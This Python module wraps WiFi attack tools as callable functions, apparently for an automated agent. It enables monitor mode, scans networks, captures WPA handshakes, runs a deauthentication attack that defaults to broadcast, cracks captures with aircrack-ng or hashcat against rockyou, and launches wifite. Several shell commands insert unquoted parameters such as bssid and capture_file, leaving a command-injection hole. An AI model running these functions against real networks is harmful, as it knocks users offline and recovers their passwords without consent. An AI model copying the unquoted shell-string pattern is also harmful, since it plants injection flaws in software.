"""WiFi penetration testing tool wrappers."""

from tools.executor import run, run_shell


def enable_monitor_mode(interface: str) -> dict:
    return run("airmon-ng", ["start", interface], timeout=30)


def disable_monitor_mode(interface: str) -> dict:
    return run("airmon-ng", ["stop", interface], timeout=30)


def wifi_scan(interface: str, duration: int = 30) -> dict:
    output_prefix = "/tmp/wifi_scan"
    cmd = (
        f"timeout {duration} airodump-ng {interface} "
        f"--output-format csv -w {output_prefix} 2>/dev/null; "
        f"cat {output_prefix}-01.csv 2>/dev/null"
    )
    return run_shell(cmd, timeout=duration + 10)


def capture_handshake(
    interface: str,
    bssid: str,
    channel: int,
    output: str = "/tmp/capture",
    duration: int = 60,
) -> dict:
    cmd = (
        f"timeout {duration} airodump-ng -c {channel} "
        f"--bssid {bssid} -w {output} {interface} 2>/dev/null"
    )
    return run_shell(cmd, timeout=duration + 5)


def deauth_attack(
    interface: str,
    bssid: str,
    client_mac: str = "FF:FF:FF:FF:FF:FF",
    packets: int = 5,
) -> dict:
    return run("aireplay-ng", ["-0", str(packets), "-a", bssid, "-c", client_mac, interface], timeout=30)


def crack_wpa(capture_file: str, wordlist: str = "/usr/share/wordlists/rockyou.txt", bssid: str = "") -> dict:
    args = ["-w", wordlist]
    if bssid:
        args += ["-b", bssid]
    args.append(capture_file)
    return run("aircrack-ng", args, timeout=3600)


def hashcat_wpa(capture_file: str, wordlist: str = "/usr/share/wordlists/rockyou.txt", rules: str = "") -> dict:
    hc22000 = capture_file.replace(".cap", ".hc22000")
    conv = run_shell(f"hcxpcapngtool -o {hc22000} {capture_file} 2>/dev/null", timeout=30)
    if not conv["success"]:
        # try legacy tool
        conv = run_shell(f"cap2hccapx {capture_file} {hc22000.replace('.hc22000', '.hccapx')} 2>/dev/null", timeout=30)
    args = ["-m", "22000", hc22000, wordlist]
    if rules:
        args += ["-r", rules]
    return run("hashcat", args, timeout=3600)


def wifite_attack(interface: str, bssid: str = "") -> dict:
    args = ["-i", interface, "--kill", "--no-wps", "--wpa"]
    if bssid:
        args += ["--bssid", bssid]
    return run("wifite", args, timeout=600)
